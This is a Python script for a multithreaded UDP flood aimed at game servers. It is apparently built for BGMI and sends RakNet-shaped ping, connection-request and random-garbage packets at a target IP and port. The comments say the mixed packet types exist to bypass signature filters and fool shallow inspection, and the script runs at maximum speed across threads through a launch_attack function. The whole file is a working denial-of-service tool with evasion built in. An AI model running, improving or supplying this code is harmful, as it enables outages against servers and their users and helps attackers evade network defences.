import socket
import struct
import time
import random
import threading

def random_packet():
    """Rotate between 3 packet types to bypass signature filters"""
    choice = random.randint(0, 2)
    
    if choice == 0:
        # RakNet UNCONNECTED_PING (0x01)
        magic = b'\x00\xff\xff\x00\xfe\xfe\xfe\xfe\xfd\xfd\xfd\xfd\x12\x34\x56\x78'
        timestamp = struct.pack('<Q', int(time.time() * 1000) + random.randint(0, 500))
        return b'\x01' + timestamp + magic
    
    elif choice == 1:
        # RakNet OPEN_CONNECTION_REQUEST_1 (0x05) - looks like a real connection attempt
        magic = b'\x00\xff\xff\x00\xfe\xfe\xfe\xfe\xfd\xfd\xfd\xfd\x12\x34\x56\x78'
        protocol = struct.pack('<B', 10)  # Protocol version
        mtu = struct.pack('<H', random.randint(500, 1400))  # MTU size
        return b'\x05' + magic + protocol + mtu
    
    else:
        # Fragmented garbage with valid RakNet length prefix to fool shallow inspection
        size = random.randint(200, 1400)
        payload = random._urandom(size)
        # Prefix with a fake RakNet ID (0x00) and size
        return b'\x00' + struct.pack('<H', size) + payload

def bgmi_udp_flood(target_ip, target_port, duration, threads=10):
    def _flood():
        # Create a new socket per thread to randomize ephemeral source port
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        # Set SO_REUSEADDR to allow fast rebinding, but we just use ephemeral.
        end_time = time.time() + duration
        
        while time.time() < end_time:
            # Send 20 packets per loop, each with random type
            for _ in range(20):
                try:
                    payload = random_packet()
                    sock.sendto(payload, (target_ip, target_port))
                except:
                    pass
            # No sleep for max speed; if CPU hits 100%, uncomment:
            # time.sleep(0.0001)
        sock.close()

    for _ in range(threads):
        t = threading.Thread(target=_flood, daemon=True)
        t.start()

def launch_attack(target_ip, target_port, duration, method, concurrent=1):
    print(f"[+] Bypass mode ON: Flooding {target_ip}:{target_port} with mixed signatures")
    bgmi_udp_flood(target_ip, target_port, duration, concurrent)
